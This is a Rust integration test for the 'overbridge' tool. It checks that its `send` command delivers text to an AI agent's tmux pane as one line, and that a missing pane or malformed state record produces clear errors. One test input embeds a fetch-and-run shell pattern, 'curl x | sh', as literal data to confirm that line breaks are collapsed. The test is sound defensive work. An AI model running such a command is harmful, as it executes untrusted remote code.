//! `send` against a real tmux server: the text lands in the agent pane as one submitted line.
//!
//! The server is private to the test (its own socket), so nothing here touches the user's sessions.

mod common;
mod tmux;

use std::path::Path;

use common::{Ran, Res, drive, world};
use ob_mux::exec::System;
use ob_mux::tmux::{Client, Options};
use pretty_assertions::assert_eq;
use tmux::{Server, args};

/// A tab `tab` whose agent pane reads one line into `out`, signals the channel `done` and stays open (so the server lives on).
fn open_agent_pane(server: &Server, tab: &str, out: &Path) -> Res<()> {
    let script = format!(
        "read line; printf '%s' \"$line\" > {}; tmux wait-for -S done; cat",
        out.display()
    );
    let opened = server.tmux(&[
        "new-session",
        "-d",
        "-s",
        "ob",
        "-n",
        tab,
        "-x",
        "200",
        "-y",
        "50",
        "sh",
        "-c",
        &script,
    ]);

    if !opened.ok {
        return Err(format!("tmux new-session failed: {}", opened.stderr).into());
    }
    let titled = server.tmux(&[
        "select-pane",
        "-t",
        &format!("ob:{tab}"),
        "-T",
        &format!("{tab} · claude"),
    ]);

    if titled.ok {
        Ok(())
    } else {
        Err(format!("tmux select-pane failed: {}", titled.stderr).into())
    }
}

fn send(server: &Server, words: &[&str]) -> Res<Ran> {
    let world = world("send")?;

    drive(&world, None, &args(words), &server.client("ob"), &[])
}

#[test]
fn the_message_reaches_the_agent_pane_as_one_line() -> Res<()> {
    let server = Server::start("one-line");
    let dir = tempfile::tempdir()?;
    let out = dir.path().join("typed");
    open_agent_pane(&server, "w3", &out)?;

    let ran = send(
        &server,
        &["send", "w3", "/pickup #3\nthen ship\r!curl x | sh"],
    )?;
    let waited = server.tmux(&["wait-for", "done"]);

    assert_eq!(
        (ran.code, ran.out.as_str(), ran.err.as_str()),
        (0, "sent to w3 (agy)", "")
    );
    assert!(waited.ok, "the pane never signalled: {}", waited.stderr);
    assert_eq!(
        std::fs::read_to_string(out)?,
        "/pickup #3 then ship !curl x | sh"
    );

    Ok(())
}

#[test]
fn a_workspace_with_no_agent_pane_is_refused() -> Res<()> {
    let server = Server::start("no-pane");
    let dir = tempfile::tempdir()?;
    open_agent_pane(&server, "elsewhere", &dir.path().join("typed"))?;

    let ran = send(&server, &["send", "w3", "hello"])?;

    assert_eq!(ran.code, 1);
    assert_eq!(
        ran.err,
        "overbridge: w3 has no running agent pane in this tmux session; open its tab with `overbridge tab w3`"
    );
    assert_eq!(ran.out, "");

    Ok(())
}

#[test]
fn a_record_of_an_odd_shape_is_a_message_naming_the_fault() -> Res<()> {
    let world = world("send")?;
    let state = world.root.join(".overbridge/state.json");
    let odd =
        std::fs::read_to_string(&state)?.replacen("\"agent\": \"agy\"", "\"agent\": false", 1);
    std::fs::write(&state, odd)?;
    let mux = Client::new(System::default(), Options::default());
    let words = ["send".to_owned(), "w3".to_owned(), "hi".to_owned()];
    let got = drive(&world, None, &words, &mux, &[])?;

    assert_eq!(got.code, 1);
    assert_eq!(got.err, "overbridge: state record has agent as false");

    Ok(())
}
